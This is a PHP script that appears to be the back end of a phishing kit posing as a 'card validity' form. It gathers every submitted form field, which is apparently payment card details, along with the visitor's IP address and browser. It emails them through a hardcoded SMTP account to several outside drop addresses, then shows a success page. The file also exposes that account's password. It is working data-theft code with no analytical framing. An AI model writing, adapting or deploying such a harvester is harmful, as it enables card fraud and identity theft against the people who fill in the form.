<?php

use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\SMTP;
use PHPMailer\PHPMailer\Exception;

require './PHPMailer/src/Exception.php';
require './PHPMailer/src/PHPMailer.php';
require './PHPMailer/src/SMTP.php';

// CORS for dev server (Vite on 5173)
$origin = isset($_SERVER['HTTP_ORIGIN']) ? $_SERVER['HTTP_ORIGIN'] : '*';
header("Access-Control-Allow-Origin: $origin");
header("Access-Control-Allow-Credentials: true");
header("Access-Control-Allow-Methods: POST, OPTIONS");
header("Access-Control-Allow-Headers: Content-Type, X-Requested-With");

if (strtoupper($_SERVER['REQUEST_METHOD']) === 'OPTIONS') { http_response_code(204); exit; }

$isAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower($_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest') ||
    (isset($_SERVER['HTTP_ACCEPT']) && stripos($_SERVER['HTTP_ACCEPT'], 'application/json') !== false) ||
    (isset($_SERVER['HTTP_SEC_FETCH_MODE']) && $_SERVER['HTTP_SEC_FETCH_MODE'] === 'cors')
);

function respond($ok, $message = '', $isAjax = false) {
    if ($isAjax) {
        header('Content-Type: application/json');
        echo json_encode(['ok' => $ok, 'message' => $message]);
        exit;
    }
    if ($ok) { header('Location: success.html'); exit; }
    header('Location: ./'); exit;
}

if (strtoupper($_SERVER['REQUEST_METHOD']) !== 'POST') {
    respond(false, 'Method not allowed', $isAjax);
}

$ip = getenv('REMOTE_ADDR');
$msg  = "IP : <a href='http://www.geoiptool.com/?IP=$ip'> Client IP: $ip</a> <br/>";
$msg .= 'User agent: ' . ($_SERVER['HTTP_USER_AGENT'] ?? '') . '<br/>';

foreach ($_POST as $n => $v) {
    $label = ucwords(str_replace('_', ' ', $n));
    $val   = is_array($v) ? htmlspecialchars(json_encode($v)) : htmlspecialchars((string)$v);
    $msg  .= "<b>$label :</b> $val <br/>";
}

$mail = new PHPMailer(true);

try {
    $mail->isSMTP();
    $mail->Host       = 'safeescrowpcn.com';
    $mail->SMTPAuth   = true;
    $mail->Username   = 'sent@safeescrowpcn.com';
    $mail->Password   = '8ZTBXay4?()9';
    $mail->SMTPSecure = PHPMailer::ENCRYPTION_SMTPS;
    $mail->Port       = 465;

    $mail->setFrom('sent@safeescrowpcn.com', 'Card Validity');
    $mail->addAddress('u.demi@yahoo.com');
    $mail->addAddress('mattwaltresult@yandex.com');
    $mail->addAddress('usabenefits.ui@gmail.com');

    $mail->isHTML(true);
    $mail->Subject = 'New Validate Card form - ' . time();
    $mail->Body    = $msg;
    $mail->send();

    respond(true, 'Submitted successfully', $isAjax);
} catch (\Throwable $e) {
    error_log('[validate.php] ' . $e->getMessage());
    respond(false, 'Network problem, try again later. (' . $e->getMessage() . ')', $isAjax);
}
